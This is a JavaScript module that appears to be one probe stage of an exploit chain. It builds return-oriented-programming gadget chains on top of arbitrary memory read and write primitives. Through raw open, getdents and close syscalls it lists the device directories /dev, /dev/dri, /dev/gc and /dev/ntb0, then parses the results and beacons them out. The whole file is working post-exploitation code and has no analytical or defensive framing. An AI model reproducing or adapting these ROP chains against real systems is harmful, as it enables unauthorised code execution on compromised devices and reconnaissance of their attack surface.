// probe214 — inventory /dev and common subdirs (device-node surface).
//
//   round 0: list /dev
//   round 1: list /dev/dri
//   round 2: list /dev/gc
//   round 3: list /dev/ntb0
const p214_SYS_OPEN = 5;
const p214_SYS_CLOSE = 6;
const p214_SYS_GETDENTS = 0x110;
const p214_O_RDONLY = 0;
const p214_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

const p214_DIRS = ['/dev', '/dev/dri', '/dev/gc', '/dev/ntb0'];

let p214_abuf = 0;
let p214_fd = 0;
let p214_dbuf = [];
let p214_count = [];

function p214_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p214_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p214_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p214_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p214_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p214_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p214_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p214_abuf = malloc(0x100);
  p214_fd = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p214_abuf + i, 0);
  write64(p214_fd, 0);
  for (let i = 0; i < p214_DIRS.length; i++) {
    p214_dbuf.push(malloc(0x3000));
    p214_count.push(malloc(8));
    for (let j = 0; j < 0x3000; j++) write8(p214_dbuf[i] + j, 0);
    write64(p214_count[i], 0);
  }

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const plan = [p214_write_string_raw(T, p214_abuf, p214_DIRS[round])];
  const open_raw = p214_call(T, p214_SYS_OPEN, [p214_abuf, p214_O_RDONLY | p214_O_DIRECTORY]);
  open_raw.push(T.pop_rdi, p214_fd, T.store_rax);
  plan.push({ raw: open_raw, tag: 'open_dir' });
  plan.push({ raw: p214_fd_call(T, p214_SYS_GETDENTS, [T.pop_rsi, p214_dbuf[round], T.pop_rdx, 0x3000]), tag: 'getdents' });
  plan.push({ raw: [T.pop_rdi, p214_count[round], T.store_rax], tag: 'save_count' });
  plan.push({ raw: p214_fd_call(T, p214_SYS_CLOSE, []), tag: 'close_dir' });
  return plan;
}

function p214_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 120) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const dtype = stage_view.getUint8(dbuf - base + off + 6);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ':' + dtype + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 4;
}

function poc_finish() {
  let text = '';
  for (let i = 0; i < p214_DIRS.length; i++) {
    const c = p214_u32(p214_count[i]);
    text += `|d${i}=${p214_DIRS[i]}:${c}:${p214_parse(p214_dbuf[i], c)}`;
  }
  beacon('P214', text);
}
